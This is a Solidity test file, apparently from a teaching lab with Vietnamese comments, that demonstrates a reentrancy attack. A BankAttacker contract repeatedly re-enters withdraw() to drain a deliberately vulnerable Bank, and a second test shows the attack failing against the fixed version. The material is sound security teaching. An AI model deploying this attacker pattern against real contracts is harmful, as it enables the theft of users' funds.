// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {Bank} from "../src/lab1-reentrancy/Bank.sol";
import {BankFixed} from "../src/lab1-reentrancy/BankFixed.sol";

/// Interface chung cho ca Bank (loi) va BankFixed (da sua), de attacker
/// dung chung mot doan code tan cong cho ca 2 ban.
interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// Hop dong cua ke tan cong.
contract BankAttacker {
    IBank public bank;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        // Chay moi khi bank chuyen tien cho ke tan cong.
        // Neu bank van con du tien, goi lai withdraw() de rut them lan nua
        // truoc khi balances[msg.sender] kip bi set ve 0.
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }
}

contract Lab1ReentrancyTest is Test {
    Bank bank;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        bank = new Bank();
        // Alice va Bob moi nguoi gui 5 ether, bank dang giu 10 ether
        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.prank(alice);
        bank.deposit{value: 5 ether}();
        vm.prank(bob);
        bank.deposit{value: 5 ether}();
    }

    function test_AttackWorksOnVulnerable() public {
        BankAttacker attacker = new BankAttacker(IBank(address(bank)));
        attacker.attack{value: 1 ether}();

        // Attacker chi gui 1 ether nhung rut duoc toan bo 11 ether
        // (10 ether cua Alice/Bob + 1 ether cua chinh minh) nho goi lai
        // withdraw() nhieu lan truoc khi balances duoc cap nhat.
        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(bank).balance, 0);
    }

    function test_AttackFailsOnFixed() public {
        BankFixed bankFixed = new BankFixed();
        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.prank(alice);
        bankFixed.deposit{value: 5 ether}();
        vm.prank(bob);
        bankFixed.deposit{value: 5 ether}();

        BankAttacker attacker = new BankAttacker(IBank(address(bankFixed)));

        // balances[msg.sender] da duoc set ve 0 truoc khi goi external call,
        // nen lan goi lai withdraw() ben trong receive() se revert voi "No balance".
        // Vi receive() duoc chay ben trong low-level call cua withdraw() lan dau,
        // revert do bi "call" nuot lai thanh ok = false, khien withdraw() lan dau
        // revert tiep voi "Transfer failed" va lam ca attack() that bai.
        vm.expectRevert("Transfer failed");
        attacker.attack{value: 1 ether}();
    }
}
